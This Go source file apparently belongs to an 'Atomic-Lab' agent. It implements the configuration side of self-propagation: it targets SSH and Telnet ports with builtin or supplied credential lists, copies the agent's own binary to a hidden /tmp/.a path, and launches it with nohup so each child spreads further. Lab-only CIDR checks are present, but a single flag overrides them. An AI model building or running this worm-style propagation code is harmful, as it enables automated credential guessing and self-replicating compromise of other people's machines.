// Package autospread implements local, self-directed lab propagation for the
// Atomic-Lab agent. It is intended only for disposable, explicitly bounded
// private/loopback lab networks.
package autospread

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strings"

	"atomic-lab/internal/propagation"
)

const (
	DefaultIntervalSec           = 60.0
	DefaultIntervalJitterPercent = 20
	DefaultScanTimeoutMS         = 800
	DefaultStartTimeoutMS        = 5000
	DefaultTargetTimeoutSec      = 60.0
	DefaultMaxConcurrency        = 4
	DefaultMaxTargetsPerRound    = 64
	DefaultRetryCooldownSec      = 300.0
	DefaultMaxRetryCooldownSec   = 3600.0
	DefaultRemotePath            = "/tmp/.a"
	RemoteConfigSuffix           = ".json"
	DefaultStartCmd              = "chmod 0600 {{remote_config}}; chmod 0700 {{remote_path}}; nohup {{remote_path}} -autospread-config {{remote_config}} >/dev/null 2>&1 & echo $!"
	MaxSSHArtifactBytes          = 64 << 20
	MaxTelnetArtifactBytes       = 4 << 20
	maxExplicitCredentials       = 128
	maxExpandedTargets           = 65536
	maxCredentialLength          = 256
	maxStartCommandLength        = 2048
	maxRemotePathLength          = 256
	maxTargetTimeoutSec          = 3600.0
	maxFailureCooldownExponent   = 16
)

// ArtifactSpec selects a local payload by runtime.GOARCH. JSON accepts either
// a single path string or an object mapping arch names to paths. The special
// object key "default" is used when the exact architecture is absent.
type ArtifactSpec struct {
	Default string
	ByArch  map[string]string
}

func (a *ArtifactSpec) UnmarshalJSON(data []byte) error {
	data = bytes.TrimSpace(data)
	if len(data) == 0 {
		return errors.New("artifact: empty value")
	}
	if data[0] == '"' {
		var single string
		if err := json.Unmarshal(data, &single); err != nil {
			return fmt.Errorf("artifact: %w", err)
		}
		a.Default = single
		a.ByArch = nil
		return nil
	}
	var mapped map[string]string
	dec := json.NewDecoder(bytes.NewReader(data))
	if err := dec.Decode(&mapped); err != nil {
		return fmt.Errorf("artifact: want path string or {arch:path}: %w", err)
	}
	a.Default = ""
	a.ByArch = make(map[string]string)
	for arch, path := range mapped {
		key := strings.ToLower(strings.TrimSpace(arch))
		if key == "default" {
			a.Default = strings.TrimSpace(path)
			continue
		}
		if key == "" || strings.TrimSpace(path) == "" {
			return fmt.Errorf("artifact: empty architecture mapping")
		}
		a.ByArch[key] = strings.TrimSpace(path)
	}
	return nil
}

func (a ArtifactSpec) MarshalJSON() ([]byte, error) {
	if len(a.ByArch) == 0 {
		return json.Marshal(a.Default)
	}
	m := make(map[string]string, len(a.ByArch)+1)
	for arch, path := range a.ByArch {
		m[arch] = path
	}
	if a.Default != "" {
		m["default"] = a.Default
	}
	return json.Marshal(m)
}

func (a ArtifactSpec) Resolve(goarch string) (string, error) {
	arch := strings.ToLower(strings.TrimSpace(goarch))
	if arch == "" {
		return "", errors.New("artifact: runtime architecture is empty")
	}
	if p := strings.TrimSpace(a.ByArch[arch]); p != "" {
		return p, nil
	}
	if p := strings.TrimSpace(a.Default); p != "" {
		return p, nil
	}
	return "", fmt.Errorf("artifact: no payload configured for architecture %q and no default", arch)
}

// ExplicitCredential is the optional username/password list form. Passwords
// are never logged or serialized into runtime status.
type ExplicitCredential struct {
	Username string `json:"username"`
	Password string `json:"password"`
}

// Config is the JSON configuration for autonomous propagation.
type Config struct {
	Enabled              bool                 `json:"enabled"`
	AllowedCIDRs         []string             `json:"allowed_cidrs"`
	ProtectedIPs         []string             `json:"protected_ips,omitempty"`
	AllowNonPrivateCIDRs bool                 `json:"allow_non_private_cidrs,omitempty"`
	Ports                []int                `json:"ports,omitempty"`
	Protocols            []string             `json:"protocols,omitempty"`
	IntervalSec          float64              `json:"interval_sec,omitempty"`
	IntervalJitterPct    *int                 `json:"interval_jitter_percent,omitempty"`
	ScanTimeoutMS        int                  `json:"scan_timeout_ms,omitempty"`
	StartTimeoutMS       int                  `json:"start_timeout_ms,omitempty"`
	TargetTimeoutSec     float64              `json:"target_timeout_sec,omitempty"`
	MaxConcurrency       int                  `json:"max_concurrency,omitempty"`
	MaxTargetsPerRound   int                  `json:"max_targets_per_round,omitempty"`
	RetryCooldownSec     float64              `json:"retry_cooldown_sec,omitempty"`
	MaxRetryCooldownSec  float64              `json:"max_retry_cooldown_sec,omitempty"`
	CredentialMode       string               `json:"credential_mode,omitempty"`
	Credentials          []ExplicitCredential `json:"credentials,omitempty"`
	Artifact             ArtifactSpec         `json:"artifact"`
	RemotePath           string               `json:"remote_path,omitempty"`
	StartCmd             string               `json:"start_cmd,omitempty"`

	baseDir string
	raw     []byte
}

func (c *Config) intervalJitter() int {
	if c.IntervalJitterPct == nil {
		return DefaultIntervalJitterPercent
	}
	return *c.IntervalJitterPct
}

func remoteConfigPath(remotePath string) string {
	return remotePath + RemoteConfigSuffix
}

// configPayload is the exact configured JSON uploaded to children when the
// config came from LoadConfig, or a normalized equivalent for programmatic
// Config values used by tests/embedding.
func (c Config) configPayload() ([]byte, error) {
	if len(c.raw) > 0 {
		return append([]byte(nil), c.raw...), nil
	}
	data, err := json.Marshal(c)
	if err != nil {
		return nil, fmt.Errorf("autospread: marshal config for upload: %w", err)
	}
	return data, nil
}

func validCredentialText(s string) bool {
	if s == "" || len(s) > maxCredentialLength {
		return false
	}
	return !strings.ContainsAny(s, "\x00\r\n")
}

func validRemotePath(p string) bool {
	if len(p) == 0 || len(p) > maxRemotePathLength || !strings.HasPrefix(p, "/") || p == "/" {
		return false
	}
	for _, r := range p {
		ok := (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '/' || r == '.' || r == '_' || r == '-'
		if !ok {
			return false
		}
	}
	for _, seg := range strings.Split(p, "/") {
		if seg == ".." {
			return false
		}
	}
	return true
}

func validStartCommand(tmpl string) error {
	if strings.TrimSpace(tmpl) == "" {
		return errors.New("autospread: start_cmd is empty")
	}
	if len(tmpl) > maxStartCommandLength {
		return fmt.Errorf("autospread: start_cmd exceeds %d bytes", maxStartCommandLength)
	}
	if strings.ContainsAny(tmpl, "\x00\r\n") {
		return errors.New("autospread: start_cmd must be a single line without control characters")
	}
	if !strings.Contains(tmpl, "{{remote_path}}") {
		return errors.New("autospread: start_cmd must contain {{remote_path}}")
	}
	if !strings.Contains(tmpl, "{{remote_config}}") {
		return errors.New("autospread: start_cmd must contain {{remote_config}} so the child receives its propagated config")
	}
	if !strings.Contains(tmpl, "-autospread-config") {
		return errors.New("autospread: start_cmd must pass -autospread-config to the child")
	}
	return nil
}

func ip4Uint(ip net.IP) (uint32, bool) {
	v4 := ip.To4()
	if v4 == nil {
		return 0, false
	}
	return binary.BigEndian.Uint32(v4), true
}

type ipRange struct{ start, end uint64 }

var labOnlyRanges = []ipRange{
	{0x0A000000, 0x0AFFFFFF}, // 10.0.0.0/8
	{0xAC100000, 0xAC1FFFFF}, // 172.16.0.0/12
	{0xC0A80000, 0xC0A8FFFF}, // 192.168.0.0/16
	{0x7F000000, 0x7FFFFFFF}, // 127.0.0.0/8
}

func cidrInLabOnly(c *net.IPNet) bool {
	ones, bits := c.Mask.Size()
	if bits != 32 {
		return false
	}
	start, ok := ip4Uint(c.IP)
	if !ok {
		return false
	}
	size := uint64(1) << uint(32-ones)
	end := uint64(start) + size - 1
	for _, r := range labOnlyRanges {
		if uint64(start) >= r.start && end <= r.end {
			return true
		}
	}
	return false
}

type portProtocol struct {
	port     int
	protocol string
}

func (c *Config) portProtocols() ([]portProtocol, error) {
	allowed := make(map[string]bool, len(c.Protocols))
	for _, p := range c.Protocols {
		allowed[p] = true
	}
	out := make([]portProtocol, 0, len(c.Ports))
	for _, port := range c.Ports {
		inferred := propagation.InferProtocol(propagation.Target{Port: port})
		switch {
		case inferred != "":
			if allowed[inferred] {
				out = append(out, portProtocol{port: port, protocol: inferred})
			}
		case len(c.Protocols) == 1:
			out = append(out, portProtocol{port: port, protocol: c.Protocols[0]})
		default:
			return nil, fmt.Errorf("autospread: port %d has no unambiguous protocol mapping; use a single protocol or a known SSH/Telnet port", port)
		}
	}
	if len(out) == 0 {
		return nil, errors.New("autospread: ports/protocols produce no usable targets")
	}
	return out, nil
}

// Normalize applies safe defaults and validates all values. It never contacts
// the network and never logs credential material.
func (c *Config) Normalize() error {
	if c == nil {
		return errors.New("autospread: nil config")
	}
	if len(c.AllowedCIDRs) == 0 {
		return errors.New("autospread: allowed_cidrs is required (fail closed)")
	}
	if len(c.AllowedCIDRs) > 64 {
		return errors.New("autospread: too many allowed_cidrs (max 64)")
	}
	seenCIDR := map[string]bool{}
	normalizedCIDRs := make([]string, 0, len(c.AllowedCIDRs))
	for _, raw := range c.AllowedCIDRs {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			return errors.New("autospread: empty allowed CIDR")
		}
		ip, n, err := net.ParseCIDR(raw)
		if err != nil {
			return fmt.Errorf("autospread: invalid allowed CIDR %q: %w", raw, err)
		}
		if ip.To4() == nil || len(n.IP) != net.IPv4len {
			return fmt.Errorf("autospread: only IPv4 allowed CIDRs are supported: %q", raw)
		}
		if !c.AllowNonPrivateCIDRs && !cidrInLabOnly(n) {
			return fmt.Errorf("autospread: CIDR %q is outside private/loopback lab ranges; set allow_non_private_cidrs=true explicitly to override", raw)
		}
		canon := n.String()
		if !seenCIDR[canon] {
			seenCIDR[canon] = true
			normalizedCIDRs = append(normalizedCIDRs, canon)
		}
	}
	c.AllowedCIDRs = normalizedCIDRs
	if len(c.ProtectedIPs) > 256 {
		return errors.New("autospread: too many protected_ips (max 256)")
	}
	for i, raw := range c.ProtectedIPs {
		ip := net.ParseIP(strings.TrimSpace(raw))
		if ip == nil || ip.To4() == nil {
			return fmt.Errorf("autospread: invalid/protected non-IPv4 address %q", raw)
		}
		c.ProtectedIPs[i] = ip.To4().String()
	}
	if len(c.Ports) == 0 {
		c.Ports = []int{22, 23, 2323}
	}
	seenPort := map[int]bool{}
	ports := make([]int, 0, len(c.Ports))
	for _, p := range c.Ports {
		if p < 1 || p > 65535 {
			return fmt.Errorf("autospread: invalid port %d", p)
		}
		if !seenPort[p] {
			seenPort[p] = true
			ports = append(ports, p)
		}
	}
	if len(ports) > 64 {
		return errors.New("autospread: too many ports (max 64)")
	}
	c.Ports = ports
	if len(c.Protocols) == 0 {
		c.Protocols = []string{"ssh", "telnet"}
	}
	seenProto := map[string]bool{}
	protos := make([]string, 0, len(c.Protocols))
	for _, p := range c.Protocols {
		p = strings.ToLower(strings.TrimSpace(p))
		if p != "ssh" && p != "telnet" {
			return fmt.Errorf("autospread: unsupported protocol %q (only ssh/telnet)", p)
		}
		if !seenProto[p] {
			seenProto[p] = true
			protos = append(protos, p)
		}
	}
	c.Protocols = protos
	if c.IntervalSec == 0 {
		c.IntervalSec = DefaultIntervalSec
	}
	if c.IntervalSec < 0 || c.IntervalSec > 86400 {
		return fmt.Errorf("autospread: interval_sec out of range: %v", c.IntervalSec)
	}
	if j := c.intervalJitter(); j < 0 || j > 100 {
		return fmt.Errorf("autospread: interval_jitter_percent out of range: %d", j)
	}
	if c.ScanTimeoutMS == 0 {
		c.ScanTimeoutMS = DefaultScanTimeoutMS
	}
	if c.ScanTimeoutMS < 0 || c.ScanTimeoutMS > 60000 {
		return fmt.Errorf("autospread: scan_timeout_ms out of range: %d", c.ScanTimeoutMS)
	}
	if c.StartTimeoutMS == 0 {
		c.StartTimeoutMS = DefaultStartTimeoutMS
	}
	if c.StartTimeoutMS < 0 || c.StartTimeoutMS > 300000 {
		return fmt.Errorf("autospread: start_timeout_ms out of range: %d", c.StartTimeoutMS)
	}
	if c.TargetTimeoutSec == 0 {
		c.TargetTimeoutSec = DefaultTargetTimeoutSec
	}
	if c.TargetTimeoutSec < 0 || c.TargetTimeoutSec > maxTargetTimeoutSec {
		return fmt.Errorf("autospread: target_timeout_sec out of range: %v", c.TargetTimeoutSec)
	}
	if c.MaxConcurrency == 0 {
		c.MaxConcurrency = DefaultMaxConcurrency
	}
	if c.MaxConcurrency < 0 || c.MaxConcurrency > 64 {
		return fmt.Errorf("autospread: max_concurrency out of range: %d", c.MaxConcurrency)
	}
	if c.MaxTargetsPerRound == 0 {
		c.MaxTargetsPerRound = DefaultMaxTargetsPerRound
	}
	if c.MaxTargetsPerRound < 0 || c.MaxTargetsPerRound > 4096 {
		return fmt.Errorf("autospread: max_targets_per_round out of range: %d", c.MaxTargetsPerRound)
	}
	if c.RetryCooldownSec == 0 {
		c.RetryCooldownSec = DefaultRetryCooldownSec
	}
	if c.RetryCooldownSec < 0 || c.RetryCooldownSec > 86400 {
		return fmt.Errorf("autospread: retry_cooldown_sec out of range: %v", c.RetryCooldownSec)
	}
	if c.MaxRetryCooldownSec == 0 {
		c.MaxRetryCooldownSec = DefaultMaxRetryCooldownSec
	}
	if c.MaxRetryCooldownSec < c.RetryCooldownSec || c.MaxRetryCooldownSec > 7*86400 {
		return fmt.Errorf("autospread: max_retry_cooldown_sec out of range: %v", c.MaxRetryCooldownSec)
	}
	if c.RemotePath == "" {
		c.RemotePath = DefaultRemotePath
	}
	if !validRemotePath(c.RemotePath) {
		return fmt.Errorf("autospread: remote_path %q must be a simple absolute path without shell metacharacters", c.RemotePath)
	}
	if rc := remoteConfigPath(c.RemotePath); !validRemotePath(rc) {
		return fmt.Errorf("autospread: derived remote config path %q is invalid or exceeds %d bytes", rc, maxRemotePathLength)
	}
	if c.StartCmd == "" {
		c.StartCmd = DefaultStartCmd
	}
	if err := validStartCommand(c.StartCmd); err != nil {
		return err
	}
	c.CredentialMode = strings.ToLower(strings.TrimSpace(c.CredentialMode))
	if c.CredentialMode == "" {
		c.CredentialMode = "builtin"
	}
	switch c.CredentialMode {
	case "builtin", "builtin+explicit", "mixed":
		c.CredentialMode = "builtin"
	case "explicit":
		if len(c.Credentials) == 0 {
			return errors.New("autospread: credential_mode=explicit requires a non-empty credentials list")
		}
	default:
		return fmt.Errorf("autospread: unsupported credential_mode %q (builtin or explicit)", c.CredentialMode)
	}
	if len(c.Credentials) > maxExplicitCredentials {
		return fmt.Errorf("autospread: too many explicit credentials (max %d)", maxExplicitCredentials)
	}
	for i, cred := range c.Credentials {
		if !validCredentialText(cred.Username) || !validCredentialText(cred.Password) {
			return fmt.Errorf("autospread: explicit credential %d has empty/invalid username or password", i+1)
		}
	}
	if path := strings.TrimSpace(c.Artifact.Default); path == "" && len(c.Artifact.ByArch) == 0 {
		return errors.New("autospread: artifact is required")
	}
	if _, err := c.portProtocols(); err != nil {
		return err
	}
	return nil
}

// LoadConfig reads, strictly decodes, normalizes and validates a JSON config.
func LoadConfig(path string) (Config, error) {
	if strings.TrimSpace(path) == "" {
		return Config{}, errors.New("autospread: config path is empty")
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return Config{}, fmt.Errorf("autospread: read config %s: %w", path, err)
	}
	dec := json.NewDecoder(bytes.NewReader(data))
	dec.DisallowUnknownFields()
	var cfg Config
	if err := dec.Decode(&cfg); err != nil {
		return Config{}, fmt.Errorf("autospread: parse config %s: %w", path, err)
	}
	if err := dec.Decode(&struct{}{}); err != io.EOF {
		return Config{}, fmt.Errorf("autospread: trailing data in config %s", path)
	}
	abs, err := filepath.Abs(path)
	if err != nil {
		return Config{}, fmt.Errorf("autospread: resolve config path: %w", err)
	}
	cfg.baseDir = filepath.Dir(abs)
	cfg.raw = append([]byte(nil), data...)
	if err := cfg.Normalize(); err != nil {
		return Config{}, err
	}
	return cfg, nil
}

// ResolveArtifactPath resolves the architecture-selected payload. Relative
// paths are tried against the process working directory first, then against
// the directory containing the config file.
func (c Config) ResolveArtifactPath(goarch string) (string, error) {
	return c.resolveArtifactPath(goarch, "")
}

func defaultSelfExecutablePath() (string, error) {
	if runtime.GOOS == "linux" {
		if _, err := os.Stat("/proc/self/exe"); err == nil {
			return "/proc/self/exe", nil
		}
	}
	p, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("autospread: resolve current executable for artifact=self: %w", err)
	}
	return filepath.Clean(p), nil
}

func (c Config) resolveArtifactPath(goarch, selfPath string) (string, error) {
	selected, err := c.Artifact.Resolve(goarch)
	if err != nil {
		return "", err
	}
	if strings.EqualFold(strings.TrimSpace(selected), "self") {
		if strings.TrimSpace(selfPath) != "" {
			return filepath.Clean(selfPath), nil
		}
		return defaultSelfExecutablePath()
	}
	if filepath.IsAbs(selected) {
		return filepath.Clean(selected), nil
	}
	if _, err := os.Stat(selected); err == nil {
		abs, aerr := filepath.Abs(selected)
		if aerr != nil {
			return "", aerr
		}
		return filepath.Clean(abs), nil
	}
	if c.baseDir != "" {
		candidates := []string{
			filepath.Join(c.baseDir, filepath.FromSlash(selected)),
			filepath.Join(filepath.Dir(c.baseDir), filepath.FromSlash(selected)),
		}
		for _, alt := range candidates {
			if _, err := os.Stat(alt); err == nil {
				return filepath.Clean(alt), nil
			}
		}
	}
	return "", fmt.Errorf("autospread: selected artifact %q not found", selected)
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func renderStartCommand(tmpl, remotePath, remoteConfig string) string {
	out := strings.ReplaceAll(tmpl, "{{remote_path}}", shellQuote(remotePath))
	return strings.ReplaceAll(out, "{{remote_config}}", shellQuote(remoteConfig))
}
